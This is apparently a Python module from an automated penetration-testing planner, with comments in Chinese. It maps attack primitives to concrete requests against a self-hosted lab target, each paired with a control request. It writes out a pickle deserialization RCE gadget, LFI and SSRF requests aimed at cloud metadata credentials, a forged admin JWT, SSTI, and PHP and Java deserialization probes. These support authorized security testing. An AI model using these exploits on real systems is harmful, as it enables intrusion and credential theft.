"""实现器（Realizer）：把原语变成真实请求（ADR-001 "落地"环节）。

分工（模型 C）：
- **搜索**决定"做哪个原语"（确定性）；
- **实现器**把原语 + 已绑定参数翻译成工具调用（模板化、可复现）；
- 没实现器的原语 → 降级为"提示 LLM"，不硬编码。

每个实现器同时给出 **control（对照）** 的构造方式：ADR-005 要求
"没有对照只能算候选"，所以对照是参数的一部分，不是可选项。
"""
from __future__ import annotations

from dataclasses import dataclass, field
from typing import Callable
from urllib.parse import quote

from app.planner.graph import Fact

# 实验室默认元数据地址（真实环境由 Engagement 决定；这里给自控靶场用）
DEFAULT_METADATA_URL = "http://127.0.0.1:8080/latest/meta-data/iam/security-credentials/lab-role"


@dataclass
class Realization:
    primitive: str
    tool: str
    args: dict
    control_args: dict = field(default_factory=dict)
    signal: dict = field(default_factory=dict)
    bind: dict = field(default_factory=dict)   # 成功后要落的事实参数
    #: 前置调用（如"先登录拿会话"）：在 probe/control 之前按顺序执行
    prelude: tuple[dict, ...] = ()
    #: 变量注入：{"sid": "set_cookies"} —— 从 prelude 最后一个结果里取值
    inject: dict = field(default_factory=dict)

    def as_dict(self) -> dict:
        return {
            "primitive": self.primitive,
            "tool": self.tool,
            "args": self.args,
            "control_args": self.control_args,
            "signal": self.signal,
            "bind": self.bind,
            "prelude": list(self.prelude),
            "inject": dict(self.inject),
        }


def _base_of(facts: list[Fact], base_url: str) -> str:
    return (base_url or "").rstrip("/")


def _path_fact(facts: list[Fact]) -> str:
    for fact in facts:
        if fact.predicate == "has_secret":
            return "secret.txt"
    return "secret.txt"


def _read_file(facts: list[Fact], base_url: str) -> Realization:
    """LFI：/api/download?name=<相对路径>；对照用不存在的文件名。"""
    path = _path_fact(facts)
    return Realization(
        primitive="http.read_file",
        tool="http_request",
        args={"method": "GET",
              "url": f"{_base_of(facts, base_url)}/api/download?name={quote(path)}"},
        control_args={"method": "GET",
                      "url": f"{_base_of(facts, base_url)}/api/download?name=no-such-file"},
        signal={"kind": "body_regex", "pattern": r"[A-Z_]{4,}=.+"},
        bind={"path": f"/srv/lab-files/{path}"},
    )


def _cloud_metadata(facts: list[Fact], base_url: str) -> Realization:
    """SSRF → 元数据：/api/fetch?url=<imds>；对照用不可达地址。"""
    base = _base_of(facts, base_url)
    probe_url = base + "/api/fetch?url=" + quote(DEFAULT_METADATA_URL, safe="")
    control_url = base + "/api/fetch?url=" + quote("http://127.0.0.1:9/none", safe="")
    return Realization(
        primitive="cloud.metadata",
        tool="http_request",
        args={"method": "GET", "url": probe_url},
        control_args={"method": "GET", "url": control_url},
        signal={"kind": "body_regex", "pattern": r"AccessKeyId|SecretAccessKey"},
        bind={"provider": "aws", "principal": "lab-role", "kind": "cloud"},
    )


def _cmd_exec(facts: list[Fact], base_url: str) -> Realization:
    """反序列化 RCE：POST /api/deserialize（pickle 载荷由调用方注入）。"""
    return Realization(
        primitive="cmd.exec",
        tool="execute_code",
        args={"language": "python", "code": _deser_probe_code()},
        control_args={"language": "python", "code": "print('benign-control')"},
        signal={"kind": "body_regex", "pattern": r"42"},
        bind={"user": "lab"},
    )


def _deser_probe_code() -> str:
    return (
        "import base64, json, pickle, urllib.request\n"
        "class E:\n"
        "    def __reduce__(self):\n"
        "        return (eval, ('6*7',))\n"
        "payload = base64.b64encode(pickle.dumps(E()))\n"
        "req = urllib.request.Request('http://sx-lab-web:8080/api/deserialize', data=payload, method='POST')\n"
        "print(urllib.request.urlopen(req, timeout=5).read().decode())\n"
    )


def _deser_python(facts: list[Fact], base_url: str) -> Realization:
    """Python pickle 反序列化 → RCE：POST /api/deserialize（base64 载荷）。"""
    import base64
    import pickle

    class _Eval:
        def __reduce__(self):
            return (eval, ("6*7",))

    probe = base64.b64encode(pickle.dumps(_Eval())).decode()
    control = base64.b64encode(pickle.dumps("benign-control")).decode()
    return Realization(
        primitive="python.pickle",
        tool="http_request",
        args={"method": "POST",
              "url": f"{_base_of(facts, base_url)}/api/deserialize",
              "body": probe,
              "headers": {"Content-Type": "application/octet-stream"}},
        control_args={"method": "POST",
                      "url": f"{_base_of(facts, base_url)}/api/deserialize",
                      "body": control,
                      "headers": {"Content-Type": "application/octet-stream"}},
        signal={"kind": "body_regex", "pattern": r'"result":\s*"?42"?'},
        bind={"user": "lab"},
    )


def _forge_session(facts: list[Fact], base_url: str) -> Realization:
    """伪造 JWT（HS256 弱密钥）→ 访问管理端；对照用错密钥签的同形 token。

    在本地把 token 算出来（不需要网络），再让 http_request 带上它——
    比让 LLM 现写脚本可复现得多。
    """
    import base64
    import hashlib
    import hmac
    import json
    import time

    def _b64(raw: bytes) -> str:
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

    claims = {"sub": "attacker", "role": "admin", "uid": 999,
              "exp": int(time.time()) + 3600}
    header = _b64(json.dumps({"alg": "HS256", "typ": "JWT"},
                             separators=(",", ":")).encode())
    payload = _b64(json.dumps(claims, separators=(",", ":")).encode())
    body = f"{header}.{payload}"
    good = hmac.new(b"lab-secret-2026", body.encode(), hashlib.sha256).digest()
    bad = hmac.new(b"definitely-wrong-secret", body.encode(), hashlib.sha256).digest()
    url = f"{_base_of(facts, base_url)}/api/admin"
    return Realization(
        primitive="auth.session_forge",
        tool="http_request",
        args={"method": "GET", "url": url,
              "headers": {"Authorization": f"Bearer {body}.{_b64(good)}"}},
        control_args={"method": "GET", "url": url,
                      "headers": {"Authorization": f"Bearer {body}.{_b64(bad)}"}},
        signal={"kind": "body_regex", "pattern": r"admin_via_forged_jwt|FAKE-ADMIN"},
        bind={"scheme": "HS256", "role": "admin"},
    )


def _upload_write(facts: list[Fact], base_url: str) -> Realization:
    """上传落地：登录 + 上传放**前置**，probe 用**回读**验证。

    为什么这样拆：``http_request`` 会复用任务会话（登录后的 cookie 自动附加），
    所以"不带会话上传"这种对照会被粘性会话污染（照样 200）。
    正确的三元组是：
      prelude = 登录 + 上传（动作）
      probe   = 回读刚上传的文件（应命中内容）
      control = 回读一个不存在的文件名（应 404）
    """
    base = _base_of(facts, base_url)
    login = {"tool": "http_request",
             "args": {"method": "POST", "url": f"{base}/login",
                      "body": '{"username":"alice","password":"alice123"}',
                      "headers": {"Content-Type": "application/json"}}}
    upload = {"tool": "http_request",
              "args": {"method": "POST", "url": f"{base}/upload?name=probe.txt",
                       "body": "SXLAB_UPLOAD_PROBE",
                       "headers": {"Content-Type": "application/octet-stream"}}}
    return Realization(
        primitive="upload.write",
        tool="http_request",
        args={"method": "GET", "url": f"{base}/uploads/probe.txt"},
        control_args={"method": "GET", "url": f"{base}/uploads/no-such-probe.txt"},
        signal={"kind": "body_regex", "pattern": r"SXLAB_UPLOAD_PROBE"},
        bind={"dir": "/uploads"},
        prelude=(login, upload),
    )


def _write_file(facts: list[Fact], base_url: str) -> Realization:
    """写文件：与上传同一条路径，但落的是"可被 Web 访问的文件"（效果=can_write_file）。"""
    plan = _upload_write(facts, base_url)
    return Realization(
        primitive="http.write_file",
        tool=plan.tool,
        args=plan.args,
        control_args=plan.control_args,
        signal=plan.signal,
        bind={"path": "/uploads/probe.txt"},
        prelude=plan.prelude,
    )


def _ssrf_fetch(facts: list[Fact], base_url: str) -> Realization:
    """SSRF：让靶场服务端去取一个**内网可达**地址；对照取不可达地址。"""
    base = _base_of(facts, base_url)
    canary = "http://sx-lab-web:8080/healthz"
    return Realization(
        primitive="ssrf.fetch",
        tool="http_request",
        args={"method": "GET", "url": f"{base}/api/fetch?url={quote(canary, safe='')}"},
        control_args={"method": "GET",
                      "url": f"{base}/api/fetch?url=" + quote("http://127.0.0.1:9/nope", safe="")},
        signal={"kind": "body_regex", "pattern": r'"ok":\s*true'},
        bind={"target": "sx-lab-web:8080", "target_host": "sx-lab-web",
              "target_port": "8080"},
    )


def _ssti_eval(facts: list[Fact], base_url: str) -> Realization:
    """模板注入：{{7*7}} 命中、{{7*6}} 对照不命中（自控靶场 fixture）。"""
    base = _base_of(facts, base_url)
    probe = "{{7*7}}"
    control = "{{7*6}}"
    return Realization(
        primitive="ssti.eval",
        tool="http_request",
        args={"method": "GET", "url": f"{base}/api/render?tpl={quote(probe, safe='')}"},
        control_args={"method": "GET",
                      "url": f"{base}/api/render?tpl={quote(control, safe='')}"},
        signal={"kind": "body_regex", "pattern": r'"result":\s*49'},
        bind={"engine": "jinja2", "user": "lab"},
    )


def _deser_php(facts: list[Fact], base_url: str) -> Realization:
    """PHP 反序列化：O: 对象命中，良性字符串对照不命中（自控靶场 fixture）。"""
    import base64

    base = _base_of(facts, base_url)
    url = f"{base}/api/deserialize/php"
    probe = base64.b64encode(b'O:12:"SXLabGadget":0:{}').decode()
    control = base64.b64encode(b's:14:"benign-control";').decode()
    return Realization(
        primitive="deser.php",
        tool="http_request",
        args={"method": "POST", "url": url, "body": probe,
              "headers": {"Content-Type": "application/octet-stream"}},
        control_args={"method": "POST", "url": url, "body": control,
                      "headers": {"Content-Type": "application/octet-stream"}},
        signal={"kind": "body_regex", "pattern": r'"marker":\s*"SXLAB_PHP_OBJECT"'},
        bind={"user": "lab"},
    )


def _deser_java(facts: list[Fact], base_url: str) -> Realization:
    """Java 反序列化：Java 序列化魔数命中，普通字节对照不命中（自控靶场 fixture）。"""
    import base64

    base = _base_of(facts, base_url)
    url = f"{base}/api/deserialize/java"
    probe = base64.b64encode(b"\xac\xed\x00\x05SXLAB").decode()
    control = base64.b64encode(b"benign-control").decode()
    return Realization(
        primitive="deser.java",
        tool="http_request",
        args={"method": "POST", "url": url, "body": probe,
              "headers": {"Content-Type": "application/octet-stream"}},
        control_args={"method": "POST", "url": url, "body": control,
                      "headers": {"Content-Type": "application/octet-stream"}},
        signal={"kind": "body_regex", "pattern": r'"marker":\s*"SXLAB_JAVA_OBJECT"'},
        bind={"user": "lab"},
    )


def _pivot_blackbox(facts: list[Fact], base_url: str) -> Realization:
    """黑盒 pivot（应用层）：借靶场服务端取数，证明能从目标侧到达内网地址。

    这是**应用层 relay**，不是 raw socket 隧道；P5 的 chisel/ligolo 类隧道仍待补。
    """
    base = _base_of(facts, base_url)
    canary = "http://127.0.0.1:8080/healthz"
    return Realization(
        primitive="pivot.blackbox",
        tool="http_request",
        args={"method": "GET", "url": f"{base}/api/fetch?url={quote(canary, safe='')}"},
        control_args={"method": "GET",
                      "url": f"{base}/api/fetch?url=" + quote("http://127.0.0.1:9/nope", safe="")},
        signal={"kind": "body_regex", "pattern": r'"ok":\s*true'},
        bind={"host": "127.0.0.1", "port": "8080", "network": "loopback"},
    )


def _credential_use(facts: list[Fact], base_url: str) -> Realization:
    """凭据经纪：principal(label) → 保险箱取明文 → 代理登录，会话落 session store。"""
    base = _base_of(facts, base_url)
    login_url = f"{base}/login"
    payload = {"username": "{{username}}", "password": "{{password}}"}
    return Realization(
        primitive="credential.use",
        tool="credential_use",
        args={"principal": "alice", "kind": "basic", "loginUrl": login_url,
              "loginPayload": payload, "roleTag": "user"},
        control_args={"principal": "sx-no-such-credential", "kind": "basic",
                      "loginUrl": login_url, "loginPayload": payload, "roleTag": "user"},
        signal={"kind": "body_regex", "pattern": r'"ok":\s*true'},
        bind={"user": "alice", "role": "user", "level": "user"},
    )


#: 原语 → 实现器。没有条目的原语走"提示 LLM"降级路径。
REALIZERS: dict[str, Callable[[list[Fact], str], Realization]] = {
    "http.read_file": _read_file,
    "cloud.metadata": _cloud_metadata,
    "cmd.exec": _cmd_exec,
    "python.pickle": _deser_python,
    "auth.session_forge": _forge_session,
    "upload.write": _upload_write,
    "http.write_file": _write_file,
    "ssrf.fetch": _ssrf_fetch,
    "ssti.eval": _ssti_eval,
    "deser.php": _deser_php,
    "deser.java": _deser_java,
    "credential.use": _credential_use,
    "pivot.blackbox": _pivot_blackbox,
}


def realize(primitive: str, facts: list[Fact], base_url: str) -> Realization | None:
    fn = REALIZERS.get(primitive)
    if fn is None:
        return None
    try:
        return fn(facts, base_url)
    except Exception:  # noqa: BLE001
        return None


def has_realizer(primitive: str) -> bool:
    return primitive in REALIZERS
